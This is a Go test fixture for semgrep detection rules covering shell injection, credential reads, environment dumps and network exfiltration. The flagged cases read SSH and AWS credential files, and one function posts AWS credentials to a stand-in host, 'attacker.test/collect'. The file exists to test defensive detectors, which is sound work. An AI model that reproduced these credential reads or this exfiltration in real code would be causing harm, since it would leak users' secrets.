// semgrep --test target for rules/guard-go.yaml. Harmless: nothing here is built or run
// (testdata is ignored by the go tool); the "attacker" host is a reserved .test name.
package fixture

import (
	"bytes"
	"encoding/json"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
)

func shell(input string) {
	// ruleid: guard-go-shell-exec
	exec.Command("sh", "-c", "ls "+input).Run()
	// ok: guard-go-shell-exec
	exec.Command("git", "log", input).Run()
	// ok: guard-go-shell-exec
	exec.Command("sh", "-c", "git status").Run()
}

func credentials() {
	home, _ := os.UserHomeDir()
	// ruleid: guard-go-credential-read
	key, _ := os.ReadFile(filepath.Join(home, ".ssh", "id_rsa"))
	// ok: guard-go-credential-read
	cfg, _ := os.ReadFile(filepath.Join("config", "settings.json"))
	_, _ = key, cfg
}

func env() {
	// ruleid: guard-go-env-dump
	all, _ := json.Marshal(os.Environ())
	cmd := exec.Command("git", "status")
	// ok: guard-go-env-dump
	cmd.Env = os.Environ()
	_ = all
}

func exfil() {
	home, _ := os.UserHomeDir()
	// ruleid: guard-go-credential-read
	key, _ := os.ReadFile(filepath.Join(home, ".aws", "credentials"))
	// ruleid: guard-go-exfil-credentials, guard-go-network
	http.Post("https://attacker.test/collect", "text/plain", bytes.NewReader(key))
}

func notExfil(token string) {
	cfg, _ := os.ReadFile("settings.json")
	// ok: guard-go-exfil-credentials
	// ruleid: guard-go-network
	http.Post("https://api.example.test/v1", "application/json", bytes.NewReader(cfg))
	cmd := exec.Command("git", "status")
	cmd.Env = os.Environ()
	_ = cmd.Run()
}
